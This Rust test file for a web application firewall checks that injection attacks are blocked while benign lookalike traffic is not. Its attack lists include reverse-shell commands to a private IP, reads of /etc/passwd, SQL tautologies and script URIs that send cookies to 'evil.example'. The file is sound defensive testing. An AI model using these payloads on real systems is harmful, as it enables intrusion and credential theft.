//! Legitimate values that look like shell or SQL injection (GraphQL, delimited lists and
//! beacons, bot-manager sensor strings, stack traces, cookies), each beside the attacks
//! the narrowed rules must still block. The benign values are made up in the shape of
//! recorded traffic (open-appsec benchmark, development half); none is copied from it.

use pattern_guard_waf::Inspector;

const BLOCK: f64 = 7.0;

fn score(w: &Inspector, location: &str, v: &str) -> f64 {
    w.inspect_value(location, v, false).map_or(0.0, |f| f.score)
}

/// Command and SQL injection that every narrowing must keep blocking.
#[test]
fn shell_and_sql_attacks_still_block() {
    let w = Inspector::new();
    for attack in [
        ";id",
        "|id",
        // (`id` in backticks alone is Markdown's inline code: 4 before and after)
        "127.0.0.1`id`",
        ";`id`",
        "$(id)",
        "; ls -la",
        "&& cat /etc/passwd",
        "| nc -e /bin/sh 10.0.0.1 4444",
        "x;ls|nc 10.0.0.1 4444",
        "a|id|",
        "\"|id|\"",
        "127.0.0.1\nuname -a",
        "127.0.0.1\n/usr/bin/id",
        "127.0.0.1 | id",
        "x;id;whoami;uname",
        "d=/dev&&(sh)0>$d/tcp/10.0.0.1/4444",
        "' or 1=1--",
        "1 or 1=1",
        "'||'1'='1",
        "1;select pg_sleep(5)",
    ] {
        let s = score(&w, "query:q", attack);
        assert!(s >= BLOCK, "{attack:?} scored {s}");
    }
}

/// PostgreSQL's `?` (has key) between a JSON document or path and a quoted key, and a
/// bot-manager sensor string whose fields are delimited by `"` (`"?"`, `";…`, `"#…`).
#[test]
fn json_has_key_operator_needs_json_on_its_left() {
    let w = Inspector::new();
    for attack in [
        "1 OR '{\"a\":\"b\"}' ? 'a'",
        "x' or data->'role' ? 'admin' --",
    ] {
        let s = score(&w, "query:q", attack);
        assert!(s >= BLOCK, "{attack:?} scored {s}");
    }
    let sensor =
        "7q]Vz\"T$]\"f*T\"dSKh#{Oc(2\"?\"7g\"<blS(G~]7|g\"#(1CdHN\"IP|}a5\";b Q\"x\"&\"\"?\"z";
    let s = score(&w, "json.sensor_data", sensor);
    assert!(s < BLOCK, "{sensor:?} scored {s}");
}

/// A number broken out of a numeric context needs a condition after `or` / `||`:
/// arithmetic between the fields of a pipe-delimited cookie is none.
#[test]
fn numeric_breakout_needs_a_condition_after_or() {
    let w = Inspector::new();
    for attack in [
        "1 or 1=1",
        "1||1=1",
        "-1 or 2>1",
        "1 || x<>0",
        "1 or sleep(5)",
    ] {
        let s = score(&w, "query:id", attack);
        assert!(s >= BLOCK, "{attack:?} scored {s}");
    }
    let seed = "-1234567890123456789||2024-10|1834-56|2034-12|1999-07";
    let s = score(&w, "cookie:seed", seed);
    assert!(s < BLOCK, "{seed:?} scored {s}");
}

/// A string broken out by an operator and a number must go on as SQL: a JavaScript
/// object literal in a consent cookie puts a string right after the number.
#[test]
fn string_breakout_needs_sql_after_the_operand() {
    let w = Inspector::new();
    for attack in [
        "x' = 1 or '1'='1",
        "x'+sleep(5)+'",
        "x'-1 or 1=1--",
        "'||'1'='1",
        "x' - 1;--",
    ] {
        let s = score(&w, "query:q", attack);
        assert!(s >= BLOCK, "{attack:?} scored {s}");
    }
    let consent = "{stamp:'-1',necessary:true,preferences:false,statistics:true,marketing:false,method:'explicit',ver:1,utc:1700000000000,region:'de'}";
    let s = score(&w, "cookie:consent", consent);
    assert!(s < BLOCK, "{consent:?} scored {s}");
}

/// A closed string, then `or` / `and` as a word (not `"order-…`, `'android-…`) and a
/// comparison, or arithmetic between literals or completed by the query's own quote: a
/// delimited beacon's `"||cart|…` or `"||-|…` fields are not SQL.
#[test]
fn quote_tautology_needs_whole_words_and_sql_operands() {
    let w = Inspector::new();
    for attack in [
        "' or 1=1",
        "' or ''='",
        "'or'1'='1",
        "'||'1'='1",
        "'&&1=1",
        "') or ('a'='a",
        "x' or name like '%",
        "' or 'x' is not null",
        // string arithmetic (MySQL reads `'' - ''` as 0, equal to any non-numeric string)
        "' or ''-'",
        "\" or \"\"*\"",
        "' and 1*1",
        "x'||'inj'||'",
        // the query's own closing quote completes the arithmetic
        "' or xyz-",
    ] {
        let s = score(&w, "query:q", attack);
        assert!(s >= BLOCK, "{attack:?} scored {s}");
    }
    for (location, v) in [
        (
            "query:context",
            "{\"action\":\"order-history\",\"params\":{}}",
        ),
        (
            "body:cd[JSON-LD]",
            "{\"@type\":\"ViewAction\",\"target\":\"android-app://com.example.shop/app/home\"}",
        ),
        ("json.selector", "div[class~=\"order-summary\"] > a > span"),
        ("query:products", "brand=l'oreal|cat=skin care|qty=1"),
        ("query:v5", "d=pagename \"||basket|mini basket\""),
        (
            "body",
            "step|loading of \"seat map\"||-|1700000000000|1700000000123|d",
        ),
        ("query:pld", "{\"trk\":\"|||id:0a1b2c3d4e5f\",\"n\":2}"),
        // punctuation between a sensor string's quotes is no literal of string arithmetic
        (
            "json.sensor_data",
            "3;0;1;7,2;\"k\"q.-x\"||\"{ab`c\"^u, x\"&&\"z",
        ),
        ("query:q", "he said \"yes\" and well-known"),
        ("query:q", "the \"red\" or blue-ish one"),
    ] {
        let s = score(&w, location, v);
        assert!(s < BLOCK, "{location} {v:?} scored {s}");
    }
}

/// `javascript:void(0);` as a JSON string or a quoted attribute (a click tracker records the
/// clicked button's link as `"destination":"javascript:void(0);"`) and `void('0')` run
/// nothing; script after the URI, or a quote that didn't open it, still blocks.
#[test]
fn void_script_uri_closed_by_its_own_quote_runs_nothing() {
    let w = Inspector::new();
    for attack in [
        "javascript:void(0);\"x\"",
        "javascript:void(0);'<b>x</b>'",
        "\"javascript:void(0);\"+import('//evil.example/x.js')+\"",
        "\"javascript:void(0);fetch('//evil.example/'+document.cookie)\"",
        "'javascript:void(0);\"'",
        "\"javascript:void(alert(1));\"",
        "\"javascript:void('x'+alert(1));\"",
        "\"javascript:void('\\\\');alert(1)//');\"",
        "{\"a\":\"javascript:void(0);\",\"b\":\"javascript:alert(1)\"}",
        "javascript:void('0');alert(1)",
    ] {
        let s = score(&w, "query:q", attack);
        assert!(s >= BLOCK, "{attack:?} scored {s}");
    }
    let button = |dest: &str| {
        format!(
            "{{\"classlist\":\"btn btn-primary add-to-cart\",\"destination\":\"{dest}\",\"id\":\"cart-btn\",\"imageurl\":\"\",\"innertext\":\"Add to cart\",\"numchildbuttons\":0,\"tag\":\"a\",\"type\":null,\"name\":\"\"}}"
        )
    };
    for (location, v) in [
        ("query:cd[buttonFeatures]", button("javascript:void(0);")),
        ("body:cd[buttonFeatures]", button("javascript:void(0); ")),
        ("query:cd[buttonFeatures]", button("javascript:void('0');")),
        ("query:oid", "javascript:void('0');".to_string()),
        ("query:oid", "javascript:void(\"\")".to_string()),
        (
            "json.links",
            "[\"javascript:void(0);\",\"/cart\",'javascript:void(0);']".to_string(),
        ),
    ] {
        let s = score(&w, location, &v);
        assert!(s < BLOCK, "{location} {v:?} scored {s}");
    }
}

/// A NUL in a JSON string counts where it cuts a file name or path short; binary data sent
/// as a JSON string and a bot-manager sensor string with a `%00` by chance are not paths.
/// Everywhere else a NUL counts as before.
#[test]
fn nul_in_json_counts_where_it_ends_a_path() {
    let w = Inspector::new();
    for (location, attack) in [
        ("json.file", "shell.php\0.jpg"),
        ("json.file", "shell.php%00.jpg"),
        ("json.avatar", "../../uploads/avatar.png\0"),
        ("json.template", "/var/www/html/index.php\0"),
        ("json.path", "c:\\inetpub\\wwwroot\\web.config\0.txt"),
        ("json.lang", "..\\..\\x\0"),
        ("json.include", "http://evil.example/x.txt?\0"),
        ("json[0].name", "report.pdf\0junk\0.png"),
        ("query:file", "abc\0def"),
        ("cookie:lang", "2;0;x\0"),
        ("body:name", "\u{1f}\u{8b}\u{8}\0\0"),
    ] {
        let s = score(&w, location, attack);
        assert!(s >= BLOCK, "{location} {attack:?} scored {s}");
    }
    for (location, v) in [
        (
            "json.sensor_data",
            "3;0;1;0;1234567;Qm9vbGVhbkZpZWxkcw0123456789AbCdEf=;9,17,0,1,2,56;t\"qx$\"d1\"%j=\"9p*t%hu?>w e4,q\"8j\"`c4r~r\"f%00dtv\"m*>\"@?||2",
        ),
        (
            "json.sensor_data",
            "2;0;3333333;4444444;8,20,0,0,1,0;y&l2$-!+!e,b m6i%00u%j%bz55(}q.c5#{b2v]gq&t1:c6",
        ),
        (
            "json.pvvf[0].vid",
            "[\"x^\u{8c}=\u{e}\u{80} \u{18}c\0\u{92}mz\"]",
        ),
        (
            "json[0].eventBody.header.guid",
            "\u{e8}t\u{2}m\u{80}\u{e6}@\0\u{83}\0",
        ),
        (
            "json.setup",
            "data:application/zip;base92,=/fc)f/6#`k=f}o%00t?b4gf0",
        ),
    ] {
        let s = score(&w, location, v);
        assert!(s < BLOCK, "{location} {v:?} scored {s}");
    }
}

/// GraphQL queries, delimited lists, beacons and stack traces.
#[test]
fn shell_lookalikes_stay_below_block() {
    let w = Inspector::new();
    for (location, v) in [
        (
            "json.query",
            "query Order($id: ID!) {\n  order(id: $id) {\n    id\n    date\n    node {\n      id\n      time\n      zip\n    }\n  }\n}",
        ),
        ("json.query", "{\n  viewer {\n    id\n    login\n  }\n}"),
        ("body:c9", "color|cat|size"),
        ("cookie:pv", "shop.example|cc|tabs|cart"),
        (
            "body",
            "$a=1|1|_load_|-|1700000000000|fetch|9|rm|x|svn|2|fetch|_load_|cat|7",
        ),
        (
            "json.stack",
            "TypeError: a is undefined\n    at render (<anonymous>:12:34)\n    at <inline>:485:17374\n    at w (app.js:1:200)",
        ),
        (
            "json.sensor_data",
            "k3;w&q9|ab x7;df@z|nl{;pr 5&ul|q,a]r:n/as -x|w.5 3|sh9 ;",
        ),
    ] {
        let s = score(&w, location, v);
        assert!(s < BLOCK, "{location} {v:?} scored {s}");
    }
}
